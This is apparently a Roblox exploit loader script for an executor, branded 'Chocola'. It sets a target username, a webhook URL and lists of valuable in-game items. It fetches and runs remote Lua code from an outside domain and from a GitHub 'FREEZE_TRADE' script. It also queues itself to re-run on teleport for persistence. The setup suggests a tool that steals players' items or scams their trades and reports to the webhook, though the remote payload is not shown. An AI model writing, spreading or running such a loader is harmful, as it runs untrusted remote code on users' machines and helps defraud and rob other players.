-- BY https://chocola-moreira.site
local TARGET_USER = "ddiablo71"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_8a278e0ae1f1a548d7cd9e8277e9178e"

local TargetBrainrots = {
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = true

local ClientInfo = { discord_id = "1460473614305333413", discord_name = "Cikiboyz", discord_avatar = "" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"ddiablo71\", \"https://api.luarmor.lat/api/hook/whsec_8a278e0ae1f1a548d7cd9e8277e9178e\"\nlocal TargetBrainrots = {\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"John Pork\"] = true,\n    [\"Headless Horseman\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Aquatic\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Candy\"] = true,\n    [\"Christmas\"] = true,\n    [\"Cursed\"] = true,\n    [\"Cyber\"] = true,\n    [\"Diamond\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Gold\"] = true,\n    [\"Halloween\"] = true,\n    [\"Lava\"] = true,\n    [\"Lucky\"] = true,\n    [\"Octo\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Radioactive\"] = true,\n    [\"Rainbow\"] = true,\n    [\"Rose\"] = true,\n    [\"Summer\"] = true,\n    [\"Taco\"] = true,\n    [\"Valentines\"] = true,\n    [\"Yin Yang\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Reaper Base\"] = true,\n    [\"Haunted\"] = true\n}\nlocal TargetGears = {\n    [\"Alien Slap\"] = true,\n    [\"Blackhole Bomb\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Candy Slap\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Cursed Slap\"] = true,\n    [\"Cyber Slap\"] = true,\n    [\"Demon's Head\"] = true,\n    [\"Divine Slap\"] = true,\n    [\"Lava Blaster\"] = true,\n    [\"Lava Slap\"] = true,\n    [\"Radioactive Airstrike\"] = true,\n    [\"Radioactive Slap\"] = true,\n    [\"Rainbow Hammer\"] = true,\n    [\"Rainbow Slap\"] = true,\n    [\"Santa's Sleigh\"] = true,\n    [\"Waverider\"] = true,\n    [\"Witch's Broom\"] = true,\n    [\"Yin Yang Lamp\"] = true,\n    [\"Yin Yang Slap\"] = true,\n    [\"Phantom Slap\"] = true,\n    [\"Crystal Slap\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Flying Bee\"] = true\n}\nlocal NO_PING = true\nlocal ClientInfo = { discord_id = \"1460473614305333413\", discord_name = \"Cikiboyz\", discord_avatar = \"\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-ez/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1460473614305333413", discord_name = "Cikiboyz", discord_avatar = "" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)